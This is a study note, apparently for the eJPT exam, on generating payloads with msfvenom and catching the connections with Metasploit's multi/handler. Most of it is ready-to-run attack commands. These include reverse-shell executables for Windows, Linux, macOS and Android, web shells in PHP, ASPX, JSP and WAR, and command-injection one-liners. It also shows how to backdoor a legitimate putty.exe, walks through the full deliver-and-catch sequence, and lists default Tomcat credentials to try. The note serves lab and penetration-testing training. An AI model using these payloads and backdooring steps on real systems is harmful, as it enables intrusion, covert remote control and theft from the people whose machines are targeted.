# msfvenom - Payload Generation

## What is msfvenom?

msfvenom is a standalone command-line tool that generates payloads outside of msfconsole. Use it when there is no Metasploit exploit module for your situation and you need to create a payload file to deliver manually.

**msfconsole exploit** → Metasploit handles packaging and delivery automatically **msfvenom** → You generate the payload, deliver it yourself, catch the connection with `multi/handler`

> msfvenom replaced two older tools: `msfpayload` (generation) and `msfencode` (encoding). Both were merged into msfvenom in 2015. Ignore any tutorials referencing the old tools.

---

## When to Use msfvenom

|Situation|Why msfvenom|
|---|---|
|File upload vulnerability — no Metasploit module|Generate a web shell or EXE, upload manually|
|SSH/FTP access to target|Transfer a payload binary, execute remotely|
|Need a Meterpreter session from a basic shell|Generate ELF/EXE, transfer and execute|
|Embedding payload in a legitimate binary|Inject into existing EXE with `-x`|
|Buffer overflow exploit — need raw shellcode|Generate with `-f c` or `-f raw`|
|Phishing delivery|Generate standalone EXE|

---

## Core Syntax

```
msfvenom -p <payload> LHOST=<your_ip> LPORT=<port> -f <format> -o <output_file>
```

```bash
# Concrete example — Windows Meterpreter reverse shell
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=10.10.14.1 LPORT=4444 -f exe -o shell.exe
```

---

## Flag Reference

|Flag|Purpose|Example|
|---|---|---|
|`-p`|Payload to use|`-p windows/x64/meterpreter_reverse_tcp`|
|`-f`|Output format|`-f exe`, `-f elf`, `-f raw`, `-f php`|
|`-o`|Output file (omit to print to stdout)|`-o shell.exe`|
|`-e`|Encoder|`-e x86/shikata_ga_nai`|
|`-i`|Encoding iterations|`-i 3`|
|`-b`|Bad characters to avoid|`-b '\x00\x0a\x0d'`|
|`-x`|Template binary (inject into existing file)|`-x putty.exe`|
|`-k`|Keep template's original behaviour when using `-x`|`-k`|
|`-a`|Override architecture|`-a x64`|
|`--platform`|Override platform|`--platform windows`|
|`-n`|Prepend NOP sled of N bytes|`-n 16`|
|`LHOST=`|Your listener IP (payload option, not a flag)|`LHOST=10.10.14.1`|
|`LPORT=`|Your listener port (payload option, not a flag)|`LPORT=4444`|

> `LHOST` and `LPORT` are payload options, not flags — no `-` prefix. Check what a payload requires with `msfvenom -p <payload> --list-options`.

---

## Staged vs Stageless — When to Choose

||Staged (`/`)|Stageless (`_`)|
|---|---|---|
|**Size**|Small initial payload|Larger — full payload in one file|
|**Reliability**|Needs stable connection for second download|More reliable — single connection|
|**Use with**|msfconsole exploit modules|msfvenom standalone files|
|**Example**|`meterpreter/reverse_tcp`|`meterpreter_reverse_tcp`|

**Rule:** Generating a standalone file with msfvenom? **Use stageless** (underscore). Working inside msfconsole? Either works, staged is the default.

**Choose staged when:**

- Buffer overflow with tight size constraint — staged minimises initial payload size
- Exploit module handles staging automatically (msfconsole default)

**Choose stageless when:**

- Generating a standalone file for manual delivery
- Intermittent or unreliable network connection — only needs to connect once
- Catching with `nc` instead of `multi/handler`

---

## Discovery Commands

```bash
# List all payloads (pipe through grep)
msfvenom -l payloads | grep windows | grep meterpreter
msfvenom -l payloads | grep linux | grep reverse

# List output formats
msfvenom -l formats

# List encoders
msfvenom -l encoders

# List platforms and architectures
msfvenom -l platforms
msfvenom -l archs

# Check what options a specific payload needs
msfvenom -p windows/x64/meterpreter/reverse_tcp --list-options
```

---

## Output Format Types

|Type|Formats|Use When|
|---|---|---|
|**Executable**|`exe`, `elf`, `macho`, `msi`, `apk`, `war`|You need a standalone file the target runs|
|**Transform**|`raw`, `c`, `python`, `powershell`, `csharp`, `hex`, `base64`|You need data to embed in an exploit, script, or loader|

**Rule:** Need a file the target runs → executable format. Need bytes to embed in something else → transform format.

---

## Common Payloads by Platform

### Windows

```bash
# Meterpreter reverse shell — EXE (stageless, most reliable for file delivery)
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=<ip> LPORT=4444 -f exe -o shell.exe

# Basic command shell — EXE
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ip> LPORT=4444 -f exe -o shell.exe

# PowerShell format (for command injection)
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=<ip> LPORT=4444 -f powershell -o shell.ps1

# MSI installer (alternative delivery)
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=<ip> LPORT=4444 -f msi -o shell.msi

# Raw shellcode for embedding in a C exploit
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=<ip> LPORT=4444 -f c
```

### Linux

```bash
# Meterpreter reverse shell — ELF
msfvenom -p linux/x64/meterpreter_reverse_tcp LHOST=<ip> LPORT=4444 -f elf -o shell.elf
# After transfer: chmod +x shell.elf && ./shell.elf

# Basic shell — ELF
msfvenom -p linux/x64/shell_reverse_tcp LHOST=<ip> LPORT=4444 -f elf -o shell.elf
```

### Web Shells

```bash
# PHP (WordPress, Joomla, custom PHP apps)
msfvenom -p php/meterpreter_reverse_tcp LHOST=<ip> LPORT=4444 -f raw -o shell.php
# Check the file starts with <?php — remove comment markers if needed

# ASPX (Windows IIS / .NET)
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=<ip> LPORT=4444 -f aspx -o shell.aspx

# JSP (Java web servers)
msfvenom -p java/meterpreter/reverse_tcp LHOST=<ip> LPORT=4444 -f jsp -o shell.jsp

# WAR (Tomcat, JBoss, GlassFish — deploy via Manager interface)
msfvenom -p java/meterpreter/reverse_tcp LHOST=<ip> LPORT=4444 -f war -o shell.war
```

### Command Injection Payloads (No File Needed)

```bash
# Python one-liner — paste directly into command execution
msfvenom -p cmd/unix/reverse_python LHOST=<ip> LPORT=4444 -f raw
# Output: python -c "exec(...)" — paste into vulnerable input

# Bash one-liner
msfvenom -p cmd/unix/reverse_bash LHOST=<ip> LPORT=4444 -f raw
```

### Other Platforms

```bash
# macOS
msfvenom -p osx/x64/meterpreter_reverse_tcp LHOST=<ip> LPORT=4444 -f macho -o shell.macho

# Android APK
msfvenom -p android/meterpreter/reverse_tcp LHOST=<ip> LPORT=4444 -o evil.apk
```

---

## Template Injection (Disguise Payload as Legitimate Binary)

Inject a payload into an existing executable — the file appears to be (and may still function as) the original application.

```bash
# Inject into putty.exe
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=<ip> LPORT=4444 \
  -x /path/to/putty.exe -f exe -o putty_backdoor.exe

# -k flag: keep original application behaviour (runs payload in separate thread)
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=<ip> LPORT=4444 \
  -x /path/to/putty.exe -k -f exe -o putty_backdoor.exe
```

**Detection risks:**

- File hash changes — integrity checking will flag it
- Digital signature becomes invalid — Windows shows "publisher could not be verified"
- AV heuristics detect legitimate binaries with injected code sections

> Useful in labs and CTFs. In real defended environments, needs additional obfuscation.

---

## Encoding

Encoding transforms payload bytes to remove bad characters or change byte patterns.

```bash
# Encode with shikata_ga_nai (3 iterations)
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=<ip> LPORT=4444 \
  -f exe -e x86/shikata_ga_nai -i 3 -o encoded.exe

# Remove specific bad characters (msfvenom auto-selects encoder)
msfvenom -p windows/x64/shell_reverse_tcp LHOST=<ip> LPORT=4444 \
  -f c -b '\x00\x0a\x0d'
```

### Encoding ≠ AV Bypass

**The common misconception:** Encoding bypasses antivirus. **The reality:** It does not work against modern AV/EDR.

Modern defences use:

- **Heuristic analysis** — examines what code does, not just what it looks like
- **Sandboxing** — executes the file, watches behaviour
- **AMSI** — intercepts scripts after decoding but before execution
- **ML models** — detect malicious patterns even in polymorphic code

The shikata_ga_nai decoder stub itself is a known signature. Encoding with 10 iterations will still be caught by virtually every modern endpoint product.

**Encoding IS useful for:**

- **Bad character removal** in buffer overflow exploits where certain bytes break the delivery channel
- **Format compliance** when a delivery channel has character set restrictions

> If you need real AV evasion, look beyond msfvenom — custom loaders, process injection, AMSI bypass, and payload obfuscation tools are the path forward. These are advanced topics beyond eJPT scope.

---

## Catching the Connection — multi/handler

`exploit/multi/handler` is Metasploit's universal listener. It works with every payload type — Meterpreter, command shells, PHP, Python, and more.

### Basic Setup

```bash
msfconsole -q
use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter_reverse_tcp   # must match msfvenom -p exactly
set LHOST <your_ip>
set LPORT 4444
show options                                       # verify before running
run
# Waiting... when payload executes on target, session opens automatically
```

### The Golden Rule — Everything Must Match

The most common reason a handler fails to catch a shell is a mismatch. Three values must be **identical** between msfvenom and multi/handler:

|Parameter|In msfvenom|In multi/handler|
|---|---|---|
|Payload|`-p windows/x64/meterpreter_reverse_tcp`|`set PAYLOAD windows/x64/meterpreter_reverse_tcp`|
|LHOST|`LHOST=10.10.14.1`|`set LHOST 10.10.14.1`|
|LPORT|`LPORT=4444`|`set LPORT 4444`|

If any differ, the connection arrives but nothing happens — no error, just silence. The most common mistake is generating stageless (`_`) but setting handler to staged (`/`) or vice versa.

### Useful Handler Options

```bash
# Run handler as background job — keeps msfconsole prompt free while waiting
run -j
# When a session opens you'll see a notification — interact with: sessions -i <id>

# Keep listening after first session (for multiple targets with same payload)
set ExitOnSession false
run -j

# Auto-run a post module immediately when any session opens
set AutoRunScript post/windows/manage/migrate
# Useful when deploying same payload to multiple hosts — consistent setup automatically
```

### Full Workflow — Generate → Deliver → Catch

```bash
# Terminal 1 — generate payload
msfvenom -p windows/x64/meterpreter_reverse_tcp LHOST=<your_ip> LPORT=4444 -f exe -o shell.exe

# Terminal 2 — start handler BEFORE delivering payload
msfconsole -q
use exploit/multi/handler
set PAYLOAD windows/x64/meterpreter_reverse_tcp
set LHOST <your_ip>
set LPORT 4444
run -j

# Terminal 1 — deliver payload (method depends on your access)
# Via SCP if you have SSH creds:
scp shell.exe user@<target>:/tmp/shell.exe
# Via SMB:
smbclient //<target>/share -N -c "put shell.exe"
# Via web upload — use browser or curl

# On target — execute (or wait for victim to run it)
# Linux:
chmod +x shell.exe && ./shell.exe
# Windows cmd:
shell.exe

# Back in msfconsole — session appears automatically
# [*] Meterpreter session 1 opened
sessions -i 1
meterpreter >
```

> **Start the handler before executing the payload** — if the payload connects back before your handler is listening, the connection is dropped and you'll need to re-execute the payload.

---

## Format Quick Reference

|Scenario|Payload|Format|
|---|---|---|
|Windows file drop|`windows/x64/meterpreter_reverse_tcp`|`-f exe`|
|Linux SSH transfer|`linux/x64/meterpreter_reverse_tcp`|`-f elf`|
|PHP file upload|`php/meterpreter_reverse_tcp`|`-f raw`|
|IIS/ASPX upload|`windows/x64/meterpreter_reverse_tcp`|`-f aspx`|
|Tomcat deploy|`java/meterpreter/reverse_tcp`|`-f war`|
|JSP upload|`java/meterpreter/reverse_tcp`|`-f jsp`|
|Python command injection|`cmd/unix/reverse_python`|`-f raw`|
|C exploit shellcode|any|`-f c`|
|PowerShell execution|`windows/x64/meterpreter_reverse_tcp`|`-f powershell`|
|macOS|`osx/x64/meterpreter_reverse_tcp`|`-f macho`|
|Android|`android/meterpreter/reverse_tcp`|(auto)|

---

## eJPT Tips

- **Stageless for standalone files** — when generating a file with msfvenom for manual delivery, always use the underscore (`_`) variant. Staged payloads need a reliable second connection to download the stage; standalone files don't always get one.
- **PHP shell — check the opening tag** — msfvenom sometimes outputs `/*<?php /**/` as the opening. If the web server doesn't execute it, open the file and fix it to `<?php`.
- **`--list-options` before generating** — confirm which options a payload requires before running the full command. Some payloads have additional required options beyond `LHOST` and `LPORT`.
- **`chmod +x` on Linux ELF files** — always required before executing. Transfer doesn't preserve execute permission.
- **WAR files for Tomcat** — if you find a Tomcat Manager interface, try default creds (`admin:admin`, `tomcat:tomcat`, `admin:s3cr3t`). If you get in, deploy a WAR shell directly through the UI.
- **multi/handler payload must match exactly** — if the connection arrives but drops immediately, the payload type in your handler doesn't match what msfvenom generated. Check staged vs stageless (`/` vs `_`).
- **Encoding for bad characters only** — don't waste time encoding payloads hoping to bypass AV in exam labs. Use encoding only when a specific bad character is causing your exploit to break.